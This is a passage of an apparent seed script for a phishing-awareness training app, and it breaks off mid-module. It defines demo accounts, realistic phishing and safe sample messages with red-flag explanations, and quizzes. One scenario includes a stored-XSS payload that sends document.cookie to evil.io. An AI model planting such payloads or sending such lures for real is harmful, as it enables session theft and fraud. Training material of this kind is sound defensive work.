import { count, eq } from "drizzle-orm";
import { db, ensureSchema } from "./index";
import {
  users,
  trainingPrograms,
  trainingModules,
  scenarios,
  safetySettings,
} from "./schema";
import { hashPassword } from "@/lib/auth";
import type {
  EmailPayload,
  ChatPayload,
  UrlPayload,
  RedFlag,
  QuizQuestion,
} from "@/lib/types";

let seedPromise: Promise<void> | null = null;

/**
 * Idempotently seeds demo users, multi-tier scenarios (Newbie/Class 1-5 to Insane/Master's),
 * training programs, and safety settings. Safe to run on existing databases.
 */
export function ensureSeeded(): Promise<void> {
  if (seedPromise) return seedPromise;
  seedPromise = (async () => {
    await ensureSchema();

    const now = new Date();

    const [{ value: userCount }] = await db
      .select({ value: count() })
      .from(users);

    if (userCount === 0) {
      await db.insert(users).values([
        {
          id: "usr_admin",
          email: "admin@breachlab.local",
          name: "Alex Mercer (Org Admin)",
          passwordHash: hashPassword("Admin123!"),
          role: "admin",
          department: "Security Operations",
          createdAt: now,
        },
        {
          id: "usr_instructor",
          email: "instructor@breachlab.local",
          name: "Maya Lin (Red Team / Instructor)",
          passwordHash: hashPassword("Instructor123!"),
          role: "instructor",
          department: "Red Team & Awareness",
          createdAt: now,
        },
        {
          id: "usr_learner",
          email: "learner@breachlab.local",
          name: "Jordan Patel (Learner)",
          passwordHash: hashPassword("Learner123!"),
          role: "learner",
          department: "Finance",
          createdAt: now,
        },
      ]);
    }

    const [{ value: settingsCount }] = await db
      .select({ value: count() })
      .from(safetySettings);

    if (settingsCount === 0) {
      await db.insert(safetySettings).values({
        id: "default",
        metadataOnlyCredentials: true,
        allowCustomSmtp: false,
        allowedDomainsJson: JSON.stringify(["breachlab.local", "example.com"]),
        updatedAt: now,
      });
    }

    // ---- SCENARIOS ACROSS ALL 5 TIERS ----
    const emailMfa: EmailPayload = {
      senderName: "Microsoft 365 Security",
      senderEmail: "no-reply@micr0soft-security-alerts.com",
      replyTo: "support@micr0soft-security-alerts.com",
      recipientEmail: "you@company.local",
      subject: "URGENT: Your MFA token expires in 2 hours — Action Required",
      receivedAt: "Today, 09:14 AM",
      headers: {
        spf: "softfail",
        dkim: "none",
        dmarc: "fail",
        returnPath: "bounce@mail-relay-192.ru",
        xOriginatingIp: "185.220.101.44",
      },
      bodyHtml:
        "We detected an unverified sign-in attempt from Frankfurt, DE. To prevent immediate account suspension, re-verify your Microsoft 365 MFA session within 2 hours.",
      links: [
        {
          label: "Verify MFA Session Now",
          href: "https://login.micr0soft-security-alerts.com/oauth2/authorize",
          isCredentialForm: true,
        },
      ],
    };

    const emailOktaSafe: EmailPayload = {
      senderName: "IT Identity Operations",
      senderEmail: "it-ops@acme-corp.internal",
      recipientEmail: "you@acme-corp.internal",
      subject: "Scheduled Okta SSO Certificate Rotation — No Action Needed",
      receivedAt: "Today, 08:30 AM",
      headers: {
        spf: "pass",
        dkim: "pass",
        dmarc: "pass",
        returnPath: "it-ops@acme-corp.internal",
        xOriginatingIp: "10.24.8.15",
      },
      bodyHtml:
        "Heads up: IT Identity Operations is rotating the internal Okta SAML signing certificate this Saturday at 02:00 UTC. You do not need to enter your password or re-enroll MFA. View the change ticket on the internal portal if needed.",
      links: [
        {
          label: "View Internal Change Ticket #CHG-4812",
          href: "https://intranet.acme-corp.internal/changes/CHG-4812",
          isCredentialForm: false,
        },
      ],
    };

    const emailCeoBec: EmailPayload = {
      senderName: "Elena Vance (CEO)",
      senderEmail: "elena.vance.exec@gmail.com",
      recipientEmail: "you@acme-corp.internal",
      subject: "Quick favor — confidential",
      receivedAt: "Yesterday, 04:48 PM",
      headers: {
        spf: "pass",
        dkim: "pass",
        dmarc: "none",
        returnPath: "elena.vance.exec@gmail.com",
        xOriginatingIp: "209.85.220.41",
      },
      bodyHtml:
        "Are you at your desk? I'm stuck in a board meeting and can't take calls. I need you to purchase 5x $100 Apple gift cards for a client appreciation surprise and send me the codes ASAP. I'll reimburse you first thing tomorrow.",
    };

    const emailHrMacro: EmailPayload = {
      senderName: "HR Compensation Team",
      senderEmail: "hr-benefits@acme-payroll-portal.net",
      recipientEmail: "you@acme-corp.internal",
      subject: "2026 Q4 Bonus Allocation Statement (Encrypted)",
      receivedAt: "Yesterday, 11:05 AM",
      headers: {
        spf: "fail",
        dkim: "none",
        dmarc: "fail",
        returnPath: "mailer@bulk-send-44.biz",
      },
      bodyHtml:
        "Please review your updated Q4 bonus allocation in the attached document. Enable macros if prompted by your viewer to decrypt the compensation table.",
      attachments: [
        {
          name: "Q4_Bonus_Statement_2026.docm",
          size: "418 KB",
          mimeType: "application/vnd.ms-word.document.macroEnabled.12",
        },
      ],
    };

    const chatSlackMfa: ChatPayload = {
      platform: "Slack",
      senderName: "IT Service Desk",
      senderHandle: "@it-helpdesk-ext",
      avatarInitials: "IT",
      isExternalBadge: true,
      messages: [
        {
          sender: "them",
          text: "Hi! We noticed your Okta session is stuck in a token loop and locking out your VPN.",
          timestamp: "10:12 AM",
        },
        {
          sender: "them",
          text: "I'm triggering a reset push to your phone now. Can you reply with the 6-digit code or tap 'Approve' so I can clear the cache?",
          timestamp: "10:13 AM",
        },
      ],
      promptActionLabel: "Send 6-digit MFA code (492817)",
    };

    const urlHomoglyph: UrlPayload = {
      displayUrl: "https://appleid.apple.com/account/manage",
      actualUrl: "https://xn--ppleid-9ta.support-verify.net/signin",
      punycodeWarning:
        "IDN Homograph detected: 'аppleid' uses Cyrillic 'а' (U+0430) encoded as xn--ppleid-9ta.",
      sslIssuer: "Let's Encrypt R3 (Valid 90-day cert)",
      pageTitle: "Manage your Apple ID — Security Verification",
      brandSpoofed: "Apple ID",
      hasCredentialForm: true,
      bodySummary:
        "Your Apple ID has been locked for security reasons. Sign in below to verify your payment method and unlock iCloud access.",
    };

    // NEWBIE (Class 1-5)
    const chatNewbieCoins: ChatPayload = {
      platform: "SMS",
      senderName: "FreeGameCoins Bot",
      senderHandle: "+1-555-0199",
      avatarInitials: "GC",
      isExternalBadge: true,
      messages: [
        {
          sender: "them",
          text: "WHOA!! You won 10,000 FREE Game Coins! 🎉",
          timestamp: "3:45 PM",
        },
        {
          sender: "them",
          text: "Just send me your game username and password so I can drop the coins into your account right now! Don't tell your parents or the secret expires!",
          timestamp: "3:45 PM",
        },
      ],
      promptActionLabel: "Send my username & password for free coins",
    };

    const emailNewbieSchoolSafe: EmailPayload = {
      senderName: "Ms. Rivera (School Library)",
      senderEmail: "library@oakwood-elementary.edu",
      recipientEmail: "student@oakwood-elementary.edu",
      subject: "Reading Club Book Fair is This Friday!",
      receivedAt: "Today, 02:10 PM",
      headers: {
        spf: "pass",
        dkim: "pass",
        dmarc: "pass",
        returnPath: "library@oakwood-elementary.edu",
      },
      bodyHtml:
        "Hello students and families! Our annual Reading Club Book Fair starts this Friday in the school gym at 1:00 PM. You do not need to click any links or share any passwords. Ask a parent or teacher if you have questions!",
    };

    // BASIC (Class 6-10)
    const chatBasicGiveaway: ChatPayload = {
      platform: "SMS",
      senderName: "StreamDrop Official",
      senderHandle: "@nitro-drops-2026",
      avatarInitials: "SD",
      isExternalBadge: true,
      messages: [
        {
          sender: "them",
          text: "Hey! Your profile was randomly selected for a FREE 1-Year Gaming Nitro + Gift Card bundle!",
          timestamp: "6:20 PM",
        },
        {
          sender: "them",
          text: "Claim in 10 minutes before we pick someone else: bit.ly/free-nitro-claim-fast",
          timestamp: "6:21 PM",
        },
      ],
      promptActionLabel: "Open shortened link (bit.ly/free-nitro-claim-fast)",
    };

    // INSANE (Master's Level / Red-Team)
    const emailInsaneOauth: EmailPayload = {
      senderName: "Microsoft Defender Compliance",
      senderEmail: "compliance@microsoft.com.sec-tenant-verify.io",
      replyTo: "compliance@sec-tenant-verify.io",
      recipientEmail: "secops@acme-corp.internal",
      subject: "[Action Required] Approve Q4 Graph API Audit App Consent",
      receivedAt: "Today, 07:02 AM",
      headers: {
        spf: "pass",
        dkim: "pass",
        dmarc: "pass",
        returnPath: "bounce@sec-tenant-verify.io",
        xOriginatingIp: "20.190.159.12",
      },
      bodyHtml:
        "To satisfy your annual SOC 2 automated compliance scan, authorize the 'TenantGuard Compliance Collector' enterprise application.\n\nRequested OAuth 2.0 delegated scopes:\n• Mail.ReadWrite (full mailbox access)\n• Files.ReadWrite.All (SharePoint & OneDrive)\n• offline_access (persistent refresh token)\n\nNo password is requested — click Accept on the Microsoft OAuth consent prompt.",
      links: [
        {
          label: "Review & Accept OAuth App Consent",
          href: "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=9f81c2b0-fake&scope=Mail.ReadWrite+Files.ReadWrite.All+offline_access&redirect_uri=https://collector.sec-tenant-verify.io/cb",
          isCredentialForm: true,
        },
      ],
    };

    const urlInsaneAitm: UrlPayload = {
      displayUrl: "https://login.company-sso.com/saml2/login",
      actualUrl: "https://login-company-sso.com.edge-auth.net/saml2/login",
      punycodeWarning:
        "AiTM Reverse-Proxy Risk: Valid TLS cert and real-time SSO proxying capture session cookies EVEN AFTER MFA succeeds.",
      sslIssuer: "DigiCert Global G2 TLS RSA SHA256 (Valid)",
      pageTitle: "Enterprise SSO — Sign In (SAML 2.0)",
      brandSpoofed: "Corporate SSO / Okta",
      hasCredentialForm: true,
      bodySummary:
        "Mirrors your exact corporate SSO branding in real time by reverse-proxying the legitimate identity provider to intercept the authenticated session cookie.",
    };

    const allSeedScenarios = [
      {
        id: "scn_newbie_gamecoins",
        slug: "newbie-free-game-coins",
        title: "Free Game Coins Secret Message",
        channel: "chat" as const,
        difficulty: "easy" as const,
        difficultyTier: "newbie" as const,
        educationLevel: "grades-1-5" as const,
        category: "kids-safety",
        isPhish: true,
        payloadJson: JSON.stringify(chatNewbieCoins),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Password Asking Trap",
            explanation:
              "Nobody—not even game helpers—ever needs your password! Keep your secrets safe.",
            severity: "high",
          },
          {
            indicator: "Secret From Parents",
            explanation:
              "If a stranger says 'don't tell your parents', stop right away and show a trusted adult.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_newbie_school_safe",
        slug: "newbie-school-book-fair",
        title: "School Library Book Fair Notice",
        channel: "email" as const,
        difficulty: "easy" as const,
        difficultyTier: "newbie" as const,
        educationLevel: "grades-1-5" as const,
        category: "safe-school-email",
        isPhish: false,
        payloadJson: JSON.stringify(emailNewbieSchoolSafe),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Safe School Message",
            explanation:
              "Sent from the real school (.edu) address, asks for zero passwords, and encourages talking to parents or teachers.",
            severity: "low",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_basic_giveaway",
        slug: "basic-fake-nitro-giveaway",
        title: "Free Gaming Nitro Giveaway DM",
        channel: "chat" as const,
        difficulty: "easy" as const,
        difficultyTier: "basic" as const,
        educationLevel: "grades-6-10" as const,
        category: "scam-links",
        isPhish: true,
        payloadJson: JSON.stringify(chatBasicGiveaway),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Too-Good-To-Be-True Giveaway + Shortened Link",
            explanation:
              "bit.ly hides the real website destination so scammers can steal your gaming account.",
            severity: "high",
          },
          {
            indicator: "10-Minute Countdown Urgency",
            explanation:
              "Scammers rush you so you don't pause to check if the account is real.",
            severity: "medium",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_hr_macro",
        slug: "hr-bonus-macro-attachment",
        title: "HR Q4 Bonus Statement (.docm)",
        channel: "email" as const,
        difficulty: "easy" as const,
        difficultyTier: "intermediate" as const,
        educationLevel: "grades-11-12" as const,
        category: "malware-delivery",
        isPhish: true,
        payloadJson: JSON.stringify(emailHrMacro),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Macro-Enabled Attachment (.docm)",
            explanation:
              "Asking the recipient to 'Enable macros' is a primary malware delivery vector.",
            severity: "high",
          },
          {
            indicator: "External Lookalike HR Domain + Failed SPF/DMARC",
            explanation:
              "HR communications should come from the verified corporate domain, not acme-payroll-portal.net.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_slack_mfa",
        slug: "slack-it-mfa-pretext",
        title: "Slack IT Helpdesk MFA Code Request",
        channel: "chat" as const,
        difficulty: "medium" as const,
        difficultyTier: "intermediate" as const,
        educationLevel: "grades-11-12" as const,
        category: "social-engineering",
        isPhish: true,
        payloadJson: JSON.stringify(chatSlackMfa),
        redFlagsJson: JSON.stringify([
          {
            indicator: "External Workspace Badge",
            explanation:
              "The sender has an external/unverified handle (@it-helpdesk-ext) rather than your internal IT team.",
            severity: "high",
          },
          {
            indicator: "MFA Code / Push Fatigue Harvesting",
            explanation:
              "Legitimate IT support will NEVER ask you to read back a 6-digit MFA code or approve an unsolicited push.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_mfa_phish",
        slug: "m365-mfa-reset-phish",
        title: "Microsoft 365 MFA Expiration Alert",
        channel: "email" as const,
        difficulty: "hard" as const,
        difficultyTier: "advanced" as const,
        educationLevel: "bachelors" as const,
        category: "credential-harvesting",
        isPhish: true,
        payloadJson: JSON.stringify(emailMfa),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Lookalike Domain (micr0soft-security-alerts.com)",
            explanation:
              "Uses a zero ('0') instead of 'o' in Microsoft, and is not an official microsoft.com domain.",
            severity: "high",
          },
          {
            indicator:
              "Failed Email Authentication (SPF softfail, DKIM none, DMARC fail)",
            explanation:
              "The Return-Path points to an unrelated relay domain and fails DMARC alignment.",
            severity: "high",
          },
          {
            indicator: "Artificial Urgency",
            explanation:
              "2-hour suspension countdown pressures the user into bypassing verification.",
            severity: "medium",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_okta_safe",
        slug: "okta-cert-rotation-safe",
        title: "IT Okta Certificate Rotation Notice",
        channel: "email" as const,
        difficulty: "medium" as const,
        difficultyTier: "advanced" as const,
        educationLevel: "bachelors" as const,
        category: "legitimate-ops",
        isPhish: false,
        payloadJson: JSON.stringify(emailOktaSafe),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Legitimate Internal Communication",
            explanation:
              "SPF, DKIM, and DMARC all pass for acme-corp.internal, and the email explicitly states no credentials or MFA actions are required.",
            severity: "low",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_ceo_bec",
        slug: "ceo-gift-card-bec",
        title: "Executive Urgent Gift Card Request",
        channel: "email" as const,
        difficulty: "medium" as const,
        difficultyTier: "advanced" as const,
        educationLevel: "bachelors" as const,
        category: "bec",
        isPhish: true,
        payloadJson: JSON.stringify(emailCeoBec),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Display Name Spoofing with Free Webmail",
            explanation:
              "The display name says 'Elena Vance (CEO)', but the actual email address is an external @gmail.com account.",
            severity: "high",
          },
          {
            indicator: "Classic BEC / Gift Card Pretext",
            explanation:
              "Requests urgent gift card purchases while claiming to be unavailable by phone ('stuck in a board meeting').",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_homoglyph_url",
        slug: "appleid-homoglyph-url",
        title: "Homoglyph Lookalike SSO Page",
        channel: "url" as const,
        difficulty: "hard" as const,
        difficultyTier: "advanced" as const,
        educationLevel: "bachelors" as const,
        category: "quishing-url",
        isPhish: true,
        payloadJson: JSON.stringify(urlHomoglyph),
        redFlagsJson: JSON.stringify([
          {
            indicator: "IDN Homograph / Punycode Attack",
            explanation:
              "The visible link text claims appleid.apple.com, but the actual destination is xn--ppleid-9ta.support-verify.net.",
            severity: "high",
          },
          {
            indicator: "HTTPS Padlock Does Not Mean Safe",
            explanation:
              "Attackers easily obtain valid Let's Encrypt TLS certificates for phishing domains.",
            severity: "medium",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_insane_oauth",
        slug: "insane-oauth-consent-grant",
        title: "Illicit OAuth Consent Grant (Graph API)",
        channel: "email" as const,
        difficulty: "hard" as const,
        difficultyTier: "insane" as const,
        educationLevel: "masters" as const,
        category: "oauth-phishing",
        isPhish: true,
        payloadJson: JSON.stringify(emailInsaneOauth),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Passing SPF/DKIM/DMARC on Attacker Subdomain",
            explanation:
              "sec-tenant-verify.io is attacker-controlled, so it passes its own SPF/DKIM/DMARC while impersonating microsoft.com via subdomain prefix.",
            severity: "high",
          },
          {
            indicator: "Over-Privileged OAuth Scopes + Redirect URI",
            explanation:
              "Mail.ReadWrite + Files.ReadWrite.All + offline_access grants persistent mailbox/file takeover without ever stealing a password.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_insane_aitm",
        slug: "insane-aitm-reverse-proxy",
        title: "AiTM Reverse-Proxy Session Hijack",
        channel: "url" as const,
        difficulty: "hard" as const,
        difficultyTier: "insane" as const,
        educationLevel: "masters" as const,
        category: "aitm-session-theft",
        isPhish: true,
        payloadJson: JSON.stringify(urlInsaneAitm),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Registrable Domain Mismatch (edge-auth.net)",
            explanation:
              "The hyphenated subdomain login-company-sso.com.edge-auth.net belongs to edge-auth.net, not company-sso.com.",
            severity: "high",
          },
          {
            indicator: "Bypasses Standard MFA via Session Cookie Proxy",
            explanation:
              "Even with a valid DigiCert TLS cert and working MFA prompt, an AiTM proxy captures the post-auth session token. Only FIDO2/Passkeys stop this.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_eviltwin_wifi",
        slug: "evil-twin-cafe-wifi-portal",
        title: "Evil-Twin Public Wi-Fi Captive Portal",
        channel: "url" as const,
        difficulty: "medium" as const,
        difficultyTier: "intermediate" as const,
        educationLevel: "grades-11-12" as const,
        category: "networking-rogue-ap",
        isPhish: true,
        payloadJson: JSON.stringify({
          displayUrl: "http://wifi-login.cafe-guest.local/sso",
          actualUrl: "http://10.0.0.1/wifi-auth?provider=microsoft",
          punycodeWarning:
            "Open unencrypted Wi-Fi captive portal demanding corporate Microsoft 365 credentials.",
          sslIssuer: "None (Unencrypted HTTP)",
          pageTitle: "Sign in with Microsoft to unlock Free Wi-Fi",
          brandSpoofed: "Microsoft 365",
          hasCredentialForm: true,
          bodySummary:
            "You connected to 'Cafe_Free_WiFi' (open signal). Enter your work email and password to enable internet access.",
        } satisfies UrlPayload),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Public Wi-Fi Asking for Work SSO Password",
            explanation:
              "Real café Wi-Fi portals never require your corporate Microsoft or Google password.",
            severity: "high",
          },
          {
            indicator: "Unencrypted HTTP (No TLS)",
            explanation:
              "Credentials submitted to http://10.0.0.1 travel in cleartext directly to the rogue AP.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_cleartext_http",
        slug: "cleartext-http-intranet-warning",
        title: "Cleartext HTTP Intranet Login Warning",
        channel: "url" as const,
        difficulty: "hard" as const,
        difficultyTier: "advanced" as const,
        educationLevel: "bachelors" as const,
        category: "networking-mitm",
        isPhish: true,
        payloadJson: JSON.stringify({
          displayUrl: "https://hr.acme-corp.internal/login",
          actualUrl: "http://hr.acme-corp.internal/login",
          punycodeWarning:
            "SSL-Strip Downgrade: Connection dropped from HTTPS to unencrypted HTTP on shared LAN.",
          sslIssuer: "None — Downgraded to HTTP/80",
          pageTitle: "HR Portal — Legacy Sign In",
          hasCredentialForm: true,
          bodySummary:
            "Browser shows 'Not Secure'. Signing in on cleartext HTTP exposes your password to any ARP-spoofing MITM sniffer on the LAN.",
        } satisfies UrlPayload),
        redFlagsJson: JSON.stringify([
          {
            indicator: "HTTPS Downgraded to Cleartext HTTP",
            explanation:
              "An attacker running ARP spoofing / SSL stripping can capture credentials in plaintext.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_xss_ticket",
        slug: "stored-xss-support-ticket",
        title: "Support Ticket Stored XSS Payload",
        channel: "chat" as const,
        difficulty: "hard" as const,
        difficultyTier: "advanced" as const,
        educationLevel: "bachelors" as const,
        category: "webapp-xss",
        isPhish: true,
        payloadJson: JSON.stringify({
          platform: "Slack",
          senderName: "External Bug Reporter",
          senderHandle: "#support-triage",
          avatarInitials: "XT",
          isExternalBadge: true,
          messages: [
            {
              sender: "them",
              text: "Can an admin open my invoice comment? It contains: <img src=x onerror=\"fetch('https://evil.io/?c='+document.cookie)\">",
              timestamp: "1:18 PM",
            },
          ],
          promptActionLabel: "Preview raw HTML comment in admin browser",
        } satisfies ChatPayload),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Stored XSS Script Payload (<img onerror=...>)",
            explanation:
              "Rendering this unescaped executes JavaScript in the admin's browser and steals document.cookie if HttpOnly is missing.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_usb_bait",
        slug: "parking-lot-usb-drop",
        title: "Parking Lot 'Executive Salaries' USB Drop",
        channel: "chat" as const,
        difficulty: "medium" as const,
        difficultyTier: "intermediate" as const,
        educationLevel: "grades-11-12" as const,
        category: "physical-baiting",
        isPhish: true,
        payloadJson: JSON.stringify({
          platform: "SMS",
          senderName: "Coworker Note",
          senderHandle: "Desk Drop",
          avatarInitials: "US",
          isExternalBadge: false,
          messages: [
            {
              sender: "them",
              text: "Found a USB stick in the lobby labeled '2026_Executive_Salaries_CONFIDENTIAL'. Should I plug it into my work laptop to see whose it is?",
              timestamp: "11:42 AM",
            },
          ],
          promptActionLabel: "Plug USB into work laptop to inspect files",
        } satisfies ChatPayload),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Classic Physical USB Baiting / BadUSB",
            explanation:
              "Never plug unknown USB drives into any device. BadUSB sticks pose as keyboards and type reverse-shell commands instantly.",
            severity: "high",
          },
        ] satisfies RedFlag[]),
      },
      {
        id: "scn_passkey_safe",
        slug: "legitimate-fido2-passkey-signin",
        title: "Legitimate Hardware Passkey Prompt",
        channel: "url" as const,
        difficulty: "hard" as const,
        difficultyTier: "insane" as const,
        educationLevel: "masters" as const,
        category: "safe-auth",
        isPhish: false,
        payloadJson: JSON.stringify({
          displayUrl: "https://login.microsoftonline.com/common/fido/get",
          actualUrl: "https://login.microsoftonline.com/common/fido/get",
          sslIssuer: "Microsoft Azure TLS Issuing CA 02 (EV Valid)",
          pageTitle: "Sign in with your Passkey (FIDO2 / WebAuthn)",
          hasCredentialForm: false,
          bodySummary:
            "Origin matches the exact legitimate domain login.microsoftonline.com and requests your hardware-bound WebAuthn passkey touch—no password field or proxy domain.",
        } satisfies UrlPayload),
        redFlagsJson: JSON.stringify([
          {
            indicator: "Verified Origin-Bound FIDO2 Authentication",
            explanation:
              "The domain matches login.microsoftonline.com exactly with a valid EV TLS cert and hardware-bound WebAuthn challenge.",
            severity: "low",
          },
        ] satisfies RedFlag[]),
      },
    ];

    for (const scn of allSeedScenarios) {
      await db
        .insert(scenarios)
        .values({ ...scn, createdBy: "usr_instructor", createdAt: now })
        .onConflictDoNothing();
      // Keep tier/education metadata synced on pre-existing rows
      await db
        .update(scenarios)
        .set({
          difficultyTier: scn.difficultyTier,
          educationLevel: scn.educationLevel,
        })
        .where(eq(scenarios.id, scn.id));
    }

    // ---- TRAINING PROGRAMS ACROSS ALL 5 TIERS ----
    const allSeedPrograms = [
      {
        id: "prg_newbie_bia",
        slug: "internet-awesome-young-explorers",
        title: "Internet Awesome for Young Explorers",
        description:
          "Fun, easy online safety basics inspired by Google Be Internet Awesome & CISA K–5: keeping secrets private and asking trusted adults.",
        category: "kids-safety",
        difficulty: "beginner" as const,
        difficultyTier: "newbie" as const,
        educationLevel: "grades-1-5" as const,
        estimatedMinutes: 10,
      },
      {
        id: "prg_basic_social",
        slug: "social-media-gaming-scam-defense",
        title: "Social Media & Gaming Scam Defense",
        description:
          "Learn to spot fake giveaways, shortened links, gaming account hijackers, and build strong passwords.",
        category: "scam-defense",
        difficulty: "beginner" as const,
        difficultyTier: "basic" as const,
        educationLevel: "grades-6-10" as const,
        estimatedMinutes: 12,
      },
      {
        id: "prg_phish_101",
        slug: "phishing-header-forensics",
        title: "Phishing & Email Header Forensics 101",
        description:
          "Learn to spot lookalike domains, inspect SPF/DKIM/DMARC authentication headers, and neutralize credential harvesting.",
        category: "phishing",
        difficulty: "intermediate" as const,
        difficultyTier: "intermediate" as const,
        educationLevel: "grades-11-12" as const,
        estimatedMinutes: 15,
      },
      {
        id: "prg_social_eng",
        slug: "social-engineering-mfa-fatigue",
        title: "Social Engineering, BEC & MFA Fatigue",
        description:
          "Defend against pretexting over Slack/Teams/SMS, executive impersonation (BEC), and push-bombing attacks.",
        category: "social-engineering",
        difficulty: "advanced" as const,
        difficultyTier: "advanced" as const,
        educationLevel: "bachelors" as const,
        estimatedMinutes: 20,
      },
      {
        id: "prg_passwords",
        slug: "passkeys-and-safe-browsing",
        title: "Passkeys, Password Hygiene & URL Inspection",
        description:
          "Understand why phishing-resistant MFA (FIDO2/Passkeys) stops homoglyph attacks and how to verify TLS/URLs.",
        category: "passwords",
        difficulty: "advanced" as const,
        difficultyTier: "advanced" as const,
        educationLevel: "bachelors" as const,
        estimatedMinutes: 12,
      },
      {
        id: "prg_insane_aitm",
        slug: "red-team-oauth-and-aitm",
        title: "Adversary Defense: OAuth Consent & AiTM Proxies",
        description:
          "Master's-level analysis of illicit OAuth consent grants, reverse-proxy MFA bypasses, token binding, and conditional access.",
        category: "red-team",
        difficulty: "advanced" as const,
        difficultyTier: "insane" as const,
        educationLevel: "masters" as const,
        estimatedMinutes: 25,
      },
    ];

    for (const prog of allSeedPrograms) {
      await db
        .insert(trainingPrograms)
        .values({
          ...prog,
          isPublished: true,
          createdBy: "usr_instructor",
          createdAt: now,
        })
        .onConflictDoNothing();
      await db
        .update(trainingPrograms)
        .set({
          difficultyTier: prog.difficultyTier,
          educationLevel: prog.educationLevel,
        })
        .where(eq(trainingPrograms.id, prog.id));
    }

    const seedModules = [
      {
        id: "mod_newbie_lesson",
        programId: "prg_newbie_bia",
        orderIndex: 1,
        title: "The 4 Super-Safe Internet Rules",
        type: "lesson" as const,
        contentMarkdown: `### 1. Share with Care
Never share your home address, school name, or phone number with strangers online.

### 2. Don't Fall for Fake
If someone offers FREE game coins, Robux, or prizes, it is almost always a trick!

### 3. Secure Your Secrets
Your password is like your toothbrush—never share it with anyone except your parents!

### 4. When in Doubt, Talk Out
If a message makes you feel weird or says "don't tell your parents", show a trusted adult immediately.`,
      },
      {
        id: "mod_newbie_quiz",
        programId: "prg_newbie_bia",
        orderIndex: 2,
        title: "Online Safety Superhero Quiz",
        type: "quiz" as const,
        contentMarkdown: "Pick the safest answer!",
        quizJson: JSON.stringify([
          {
            id: "qn1",
            prompt:
              "A stranger in a game chat promises 5,000 free coins if you type your password. What do you do?",
            options: [
              "Type my password quickly",
              "Close the chat and tell a parent or teacher",
            ],
            correctIndex: 1,
            explanation:
              "Real game helpers never ask for your password. Telling a trusted adult keeps you safe!",
          },
        ] satisfies QuizQuestion[]),
      },
      {
        id: "mod_basic_lesson",
        programId: "prg_basic_social",
        orderIndex: 1,
        title: "Spotting DM Scams & Short Links",
        type: "lesson" as const,
        contentMarkdown: `### Shortened URLs Hide the Truth
Links like \`bit.ly/free-nitro\` hide where they actually go. Always hover or check before tapping.

### Account Takeover Red Flags
- Random strangers offering gift cards or free subscriptions.
- Countdown timers ("Claim in 10 minutes!").
- Asking you to log in on a strange page to "verify" your giveaway.`,
      },
      {
        id: "mod_basic_quiz",
        programId: "prg_basic_social",
        orderIndex: 2,
        title: "Social Scam Check",
        type: "quiz" as const,
        contentMarkdown: "Test your scam-spotting instincts.",
        quizJson: JSON.stringify([
          {
            id: "qb1",
            prompt:
              "Why do scammers use shortened links (like bit.ly) in giveaway DMs?",
            options: [
              "To make websites load faster",
              "To hide the suspicious real domain name until you click",
            ],
            correctIndex: 1,
            explanation:
              "Link shorteners mask the real destination domain, making phishing pages harder to spot.",
          },
        ] satisfies QuizQuestion[]),
      },
      {
        id: "mod_phish_lesson",
        programId: "prg_phish_101",
        orderIndex: 1,
        title: "Anatomy of a Phishing Email & Headers",
        type: "lesson" as const,
        contentMarkdown: `### 1. Look Beyond the Display Name
Attackers can set any display name (e.g., \`Microsoft Security\` or \`CEO\`). Always inspect the actual email address after the \`<\` bracket.

### 2. SPF, DKIM, and DMARC
- **SPF (Sender Policy Framework):** Checks if the sending IP is authorized by the domain's DNS.
- **DKIM (DomainKeys Identified Mail):** Cryptographic signature proving the email wasn't altered.
- **DMARC:** Ensures the visible \`From\` domain aligns with SPF/DKIM.`,
      },
      {
        id: "mod_phish_quiz",
        programId: "prg_phish_101",
        orderIndex: 2,
        title: "Header Forensics Knowledge Check",
        type: "quiz" as const,
        contentMarkdown: "Test your ability to identify email spoofing indicators.",
        quizJson: JSON.stringify([
          {
            id: "q1",
            prompt:
              "An email claims to be from your CEO, but the Return-Path is a personal @gmail.com address and DMARC is 'none'. What is this?",
            options: [
              "A normal mobile email client behavior",
              "Display name spoofing / Business Email Compromise (BEC)",
              "An expired TLS certificate",
            ],
            correctIndex: 1,
            explanation:
              "Attackers frequently set the display name to an executive's name while sending from free webmail accounts.",
          },
          {
            id: "q2",
            prompt:
              "Which email authentication check verifies that the visible 'From' domain aligns with SPF or DKIM?",
            options: ["DMARC", "SMTP Banner", "WHOIS"],
            correctIndex: 0,
            explanation:
              "DMARC enforces alignment between the header From domain and the SPF/DKIM authenticated domains.",
          },
        ] satisfies QuizQuestion[]),
      },
      {
        id: "mod_social_lesson",
        programId: "prg_social_eng",
        orderIndex: 1,
        title: "Pretexting, BEC & MFA Push Fatigue",
        type: "lesson" as const,
        contentMarkdown: `### Golden Rules
1. **Never share 6-digit OTP codes** with anyone—even IT.
2. **Verify out-of-band**: Call executives on a known internal number before wire transfers or gift card purchases.
3. **Report repeated MFA pushes**: They mean your password is likely compromised.`,
      },
      {
        id: "mod_social_quiz",
        programId: "prg_social_eng",
        orderIndex: 2,
